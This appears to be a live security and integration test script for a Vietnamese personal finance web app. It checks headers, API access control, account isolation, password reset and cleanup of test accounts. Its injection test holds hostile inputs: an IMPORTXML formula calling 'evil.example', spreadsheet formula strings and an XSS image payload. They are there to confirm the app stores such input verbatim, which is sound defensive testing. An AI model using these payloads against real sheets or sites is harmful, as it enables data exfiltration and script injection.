// Kiểm thử trực tiếp trên https://fingolden.online (tạo 2 tài khoản thử rồi xoá sạch)
import fs from 'fs';
const BASE = process.env.BASE || 'https://fingolden.online';
const GAS = process.env.GAS_DIRECT || '';
const demo = JSON.parse(fs.readFileSync(process.env.DEMO || new URL('./fixtures/excel-sample.json', import.meta.url), 'utf8'));
let pass = 0, fail = 0;
const QUIET = !!process.env.QUIET;
const ok = (c, m) => { if (c) { pass++; if (!QUIET) console.log('ok  ', m); } else { fail++; console.log('FAIL', m); } };
const api = async (body, hdr = {}) => {
  const r = await fetch(BASE + '/api/gas', { method: 'POST', headers: Object.assign({ 'Content-Type': 'text/plain;charset=utf-8', Origin: BASE }, hdr), body: typeof body === 'string' ? body : JSON.stringify(body) });
  let j = null; try { j = await r.json(); } catch (e) { j = { ok: false, error: 'non-json ' + r.status }; }
  j._status = r.status; return j;
};
const ts = Date.now().toString(36);
const EA = `live-a-${ts}@test.fingolden.online`, EB = `live-b-${ts}@test.fingolden.online`;
const t0 = Date.now();
try {
  const home = await fetch(BASE + '/'); const html = await home.text();
  ok(home.status === 200 && html.includes('assets/boot.js'), 'trang chủ tải được');
  const csp = home.headers.get('content-security-policy') || '';
  ok(/script-src 'self'/.test(csp) && /frame-ancestors 'none'/.test(csp), 'có Content-Security-Policy chặt');
  ok(home.headers.get('x-frame-options') === 'DENY' && home.headers.get('x-content-type-options') === 'nosniff', 'có X-Frame-Options, nosniff');
  ok(!html.includes('script.google.com'), 'trang không chứa link Apps Script');
  for (const f of ['assets/config.js', 'assets/api.js', 'assets/core.js', 'api/gas.js']) {
    const r = await fetch(BASE + '/' + f + '?v=5'); const t = await r.text();
    ok(!/macros\/s\/AKfy/.test(t), 'không lộ link Apps Script trong ' + f + ' (' + r.status + ')');
  }
  for (const f of ['apps-script/Code.gs', 'tests/gas.test.js', 'README.md']) ok((await fetch(BASE + '/' + f)).status === 404, 'không công khai ' + f);
  const ping = await (await fetch(BASE + '/api/gas?ping=1')).json();
  ok(ping.gas && ping.gas.ok && ping.gas.version >= (process.env.EXPECT_VERSION || '1.3.0'), 'máy chủ gọi được Apps Script (' + JSON.stringify(ping.gas) + ')');
  if (GAS) {
    const d = await (await fetch(GAS, { method: 'POST', headers: { 'Content-Type': 'text/plain' }, body: '{"action":"ping"}', redirect: 'follow' })).json().catch(() => ({}));
    ok(d.code === 'FORBIDDEN', 'gọi thẳng Apps Script không có khoá bị chặn (' + JSON.stringify(d) + ')');
    const d2 = await (await fetch(GAS, { method: 'POST', headers: { 'Content-Type': 'text/plain' }, body: '{"action":"login","email":"nobody@test.fingolden.online","password":"123456"}', redirect: 'follow' })).json().catch(() => ({}));
    ok(d2.code === 'FORBIDDEN', 'gọi thẳng Apps Script để đăng nhập bị chặn');
  }
  // ---- chặn ở proxy
  ok((await api({ action: 'ping' }, { Origin: 'https://evil.example' }))._status === 403, 'trang web lạ gọi API bị chặn (403)');
  ok((await api({ action: 'eval' }))._status === 400, 'hành động lạ bị chặn (400)');
  ok((await api('<script>'))._status === 400, 'dữ liệu rác bị chặn (400)');
  ok(!(await api({ action: 'load' })).ok, 'không có token không đọc được dữ liệu');
  ok(!(await api({ action: 'load', token: 'a'.repeat(64) })).ok, 'token giả không đọc được dữ liệu');
  // ---- đăng ký / đăng nhập
  const ra = await api({ action: 'register', email: EA, password: 'Test#12345', name: '=Users!B2' });
  ok(ra.ok && ra.token, 'đăng ký tài khoản thử A ' + (ra.error || ''));
  ok(ra.user && ra.user.name === '=Users!B2', 'tên dạng công thức được giữ nguyên văn');
  const rb = await api({ action: 'register', email: EB, password: 'Test#12345' });
  ok(rb.ok, 'đăng ký tài khoản thử B');
  ok(!(await api({ action: 'register', email: EA, password: 'Test#12345' })).ok, 'không đăng ký trùng email');
  ok(!(await api({ action: 'login', email: EA, password: 'sai-mat-khau' })).ok, 'sai mật khẩu bị từ chối');
  const la = await api({ action: 'login', email: EA, password: 'Test#12345' });
  ok(la.ok, 'đăng nhập A');
  const A = la.token, B = rb.token;
  // ---- dữ liệu
  const L0 = await api({ action: 'load', token: A });
  ok(L0.ok && L0.tables.Transactions.length === 0, 'tài khoản mới chưa có dữ liệu');
  const ops = Object.keys(demo).map((t) => ({ op: 'replace', table: t, rows: demo[t] }));
  const t1 = Date.now(); const bres = await api({ action: 'batch', token: A, ops });
  ok(bres.ok, 'nạp toàn bộ dữ liệu mẫu (' + ops.length + ' bảng) trong ' + ((Date.now() - t1) / 1000).toFixed(1) + 's ' + (bres.error || ''));
  const t2 = Date.now(); const L1 = await api({ action: 'load', token: A });
  ok(L1.ok && Object.keys(demo).every((t) => L1.tables[t].length === demo[t].length), 'đọc lại đủ mọi bảng trong ' + ((Date.now() - t2) / 1000).toFixed(1) + 's (' + L1.tables.Transactions.length + ' giao dịch)');
  const sample = demo.Transactions[10]; const back = L1.tables.Transactions.find((t) => t.id === sample.id);
  ok(back && back.amount === sample.amount && back.date === sample.date && back.item === sample.item, 'giao dịch đọc lại khớp từng trường');
  ok(L1.market && Array.isArray(L1.market.latest), 'load kèm giá thị trường');
  ok((await api({ action: 'load', token: B })).tables.Transactions.length === 0, 'B không thấy dữ liệu của A');
  // trùng id giữa 2 người
  await api({ action: 'save', token: B, table: 'Transactions', rows: [{ id: sample.id, amount: 1, date: '2026-01-01', direction: 'Cash Out' }] });
  await api({ action: 'remove', token: B, table: 'Transactions', ids: [demo.Transactions[11].id] });
  const L2 = await api({ action: 'load', token: A });
  ok(L2.tables.Transactions.find((t) => t.id === sample.id).amount === sample.amount && L2.tables.Transactions.length === demo.Transactions.length, 'B không sửa/xoá được dữ liệu của A dù trùng id');
  // chèn công thức
  const evil = ['=1+1', '=Users!D2', "+IMPORTXML(\"http://evil.example/\",\"//a\")", '-SUM(1)', '@A1', '<img src=x onerror=alert(1)>'];
  const sv = await api({ action: 'save', token: A, table: 'Transactions', rows: evil.map((e, i) => ({ id: 'live_evil_' + i, date: '2026-11-28', direction: 'Cash Out', amount: 1, content: e, note: e, counterparty: e })) });
  ok(sv.ok, 'lưu nội dung có ký tự nguy hiểm');
  const L3 = await api({ action: 'load', token: A });
  ok(evil.every((e, i) => { const r = L3.tables.Transactions.find((t) => t.id === 'live_evil_' + i); return r && r.content === e && r.note === e && r.counterparty === e; }), 'Google Sheet lưu nguyên văn, không chạy công thức');
  // sửa / xoá
  await api({ action: 'save', token: A, table: 'Transactions', rows: [Object.assign({}, sample, { amount: 777 })] });
  await api({ action: 'remove', token: A, table: 'Transactions', ids: ['live_evil_0'] });
  const L4 = await api({ action: 'load', token: A });
  ok(L4.tables.Transactions.find((t) => t.id === sample.id).amount === 777 && !L4.tables.Transactions.some((t) => t.id === 'live_evil_0'), 'sửa và xoá giao dịch');
  // giới hạn
  // sổ tiết kiệm (Apps Script 1.4.0)
  if (L1.tables.Deposits) {
    const dep = { id: 'live_dep', name: 'Sổ thử =1+1', bank: 'ACB', account: 'Tài khoản tiết kiệm', principal: 100000000, open_date: '2026-06-15', term_months: 6, rate: 0.055, payout: 'end', on_maturity: 'renew_all', to_account: 'Tài khoản A (chi tiêu)', early_rate: 0.001, status: 'open', paid_until: '', close_date: '', note: '' };
    ok((await api({ action: 'batch', token: A, ops: [{ op: 'save', table: 'Deposits', rows: [dep] }] })).ok, 'lưu sổ tiết kiệm');
    const D1 = (await api({ action: 'load', token: A })).tables.Deposits.find((d) => d.id === 'live_dep') || {};
    ok(D1.principal === 100000000 && D1.rate === 0.055 && D1.term_months === 6 && D1.open_date === '2026-06-15' && D1.name === dep.name, 'đọc lại sổ tiết kiệm đúng kiểu số / ngày / tên dạng công thức');
    ok((await api({ action: 'load', token: B })).tables.Deposits.length === 0, 'B không thấy sổ tiết kiệm của A');
    ok((await api({ action: 'batch', token: A, ops: [{ op: 'save', table: 'Deposits', rows: [Object.assign({}, dep, { status: 'closed', close_date: '2026-11-20', paid_until: '2026-11-20' })] }] })).ok, 'tất toán sổ');
    const D2 = (await api({ action: 'load', token: A })).tables.Deposits.find((d) => d.id === 'live_dep') || {};
    ok(D2.status === 'closed' && D2.close_date === '2026-11-20', 'cập nhật trạng thái sổ');
    ok((await api({ action: 'batch', token: A, ops: [{ op: 'remove', table: 'Deposits', ids: ['live_dep'] }] })).ok && !(await api({ action: 'load', token: A })).tables.Deposits.length, 'xoá sổ tiết kiệm');
  } else ok(!process.env.EXPECT_DEPOSITS, 'máy chủ có bảng Deposits');
  // trả góp nhiều hình thức (Apps Script 1.5.0)
  if (process.env.EXPECT_VERSION >= '1.5.0') {
    const ins = { id: 'live_inst', name: 'Điện thoại =SUM(1)', total: 10000000, months: 10, paid_count: 1, note: '', kind: 'finance', provider: 'Home Credit', account: 'Tài khoản A (chi tiêu)', first_due: '2026-12-10', rate: 0.24, method: 'flat', fee_pct: 0.01, fee_once: 500000, fee_monthly: 11000, prepay_pct: 0.05, down_payment: 3000000 };
    ok((await api({ action: 'batch', token: A, ops: [{ op: 'save', table: 'Installments', rows: [ins] }] })).ok, 'lưu khoản trả góp có hình thức, lãi, phí');
    const LI = await api({ action: 'load', token: A });
    const I1 = LI.tables.Installments.find((x) => x.id === 'live_inst') || {};
    ok(LI.version === '1.5.0', 'load trả về phiên bản máy chủ 1.5.0');
    ok(['total', 'months', 'paid_count', 'rate', 'fee_pct', 'fee_once', 'fee_monthly', 'prepay_pct', 'down_payment'].every((k) => I1[k] === ins[k]) && I1.first_due === '2026-12-10' && I1.kind === 'finance' && I1.method === 'flat' && I1.name === ins.name, 'đọc lại trả góp đúng kiểu số, ngày, chữ (kể cả tên dạng công thức)');
    ok(!(await api({ action: 'load', token: B })).tables.Installments.some((x) => x.id === 'live_inst'), 'B không thấy trả góp của A');
    ok((await api({ action: 'batch', token: A, ops: [{ op: 'remove', table: 'Installments', ids: ['live_inst'] }] })).ok && !(await api({ action: 'load', token: A })).tables.Installments.some((x) => x.id === 'live_inst'), 'xoá khoản trả góp');
  }
  ok(!(await api({ action: 'save', token: A, table: 'Users', rows: [{ id: 'x' }] })).ok, 'không ghi được bảng Users');
  ok(!(await api({ action: 'batch', token: A, ops: Array.from({ length: 41 }, () => ({ op: 'save', table: 'Budget', rows: [] })) })).ok, 'giới hạn số thao tác / lần');
  // giá thị trường
  const t3 = Date.now(); const mk = await api({ action: 'refreshMarket', token: A, codes: ['FPT', 'VNM'], force: true });
  const M = {}; ((mk.market && mk.market.latest) || []).forEach((r) => { M[r.code] = r; });
  console.log('     giá:', JSON.stringify(Object.values(M).map((r) => [r.code, r.buy || '', r.sell || '', r.price || '', r.date, r.source])), 'lỗi:', JSON.stringify((mk.result && mk.result.errors) || []), ((Date.now() - t3) / 1000).toFixed(1) + 's');
  ok(mk.ok, 'cập nhật giá thị trường ' + (mk.error || ''));
  ok(M.USD && M.USD.buy > 20000 && M.USD.buy < 40000 && M.USD.sell >= M.USD.buy, 'USD chợ đen mua/bán hợp lý');
  ok(M.SJC && M.SJC.buy > 50e6 && M.SJC.sell >= M.SJC.buy, 'vàng SJC (đồng/lượng) hợp lý');
  ok(M.FPT && M.FPT.price > 10000, 'giá cổ phiếu FPT');
  ok(M.VNM && M.VNM.price > 10000, 'giá cổ phiếu VNM');
  // quên mật khẩu (không gửi mail thật tới địa chỉ thử)
  const ghost = `nobody-${ts}@test.fingolden.online`;
  const f1 = await api({ action: 'forgotPassword', email: ghost });
  ok(f1.ok && /Nếu email đã đăng ký/.test(f1.message), 'quên mật khẩu: trả lời chung, không tiết lộ email có tồn tại');
  const f2 = await api({ action: 'forgotPassword', email: ghost });
  ok(!f2.ok && /1 phút/.test(f2.error), 'quên mật khẩu: gửi lại ngay bị chặn');
  ok(!(await api({ action: 'forgotPassword', email: 'not-an-email' })).ok, 'quên mật khẩu: email sai định dạng bị từ chối');
  ok(!(await api({ action: 'setNewPassword', token: A, newPassword: 'Hack#12345' })).ok, 'không đặt mật khẩu mới khi chưa dùng mã tạm (cần mật khẩu cũ)');
  // phiên đăng nhập
  const A2 = (await api({ action: 'login', email: EA, password: 'Test#12345' })).token;
  ok((await api({ action: 'changePassword', token: A, oldPassword: 'Test#12345', newPassword: 'Test#67890' })).ok, 'đổi mật khẩu');
  ok((await api({ action: 'load', token: A })).ok && !(await api({ action: 'load', token: A2 })).ok, 'đổi mật khẩu đăng xuất thiết bị khác');
  ok((await api({ action: 'logout', token: B })).ok && !(await api({ action: 'load', token: B })).ok, 'đăng xuất vô hiệu token');
} finally {
  // dọn dẹp
  for (const [e, pws] of [[EA, ['Test#67890', 'Test#12345']], [EB, ['Test#12345']]]) {
    for (const pw of pws) {
      const l = await api({ action: 'login', email: e, password: pw });
      if (l.ok) { const d = await api({ action: 'deleteAccount', token: l.token, password: pw }); ok(d.ok, 'xoá tài khoản thử ' + e.slice(0, 7)); break; }
    }
  }
  ok(!(await api({ action: 'login', email: EA, password: 'Test#67890' })).ok, 'tài khoản thử đã bị xoá khỏi Google Sheet');
  console.log(`\n${pass} đạt, ${fail} lỗi – ${((Date.now() - t0) / 1000).toFixed(0)}s`);
  process.exitCode = fail ? 1 : 0;
}
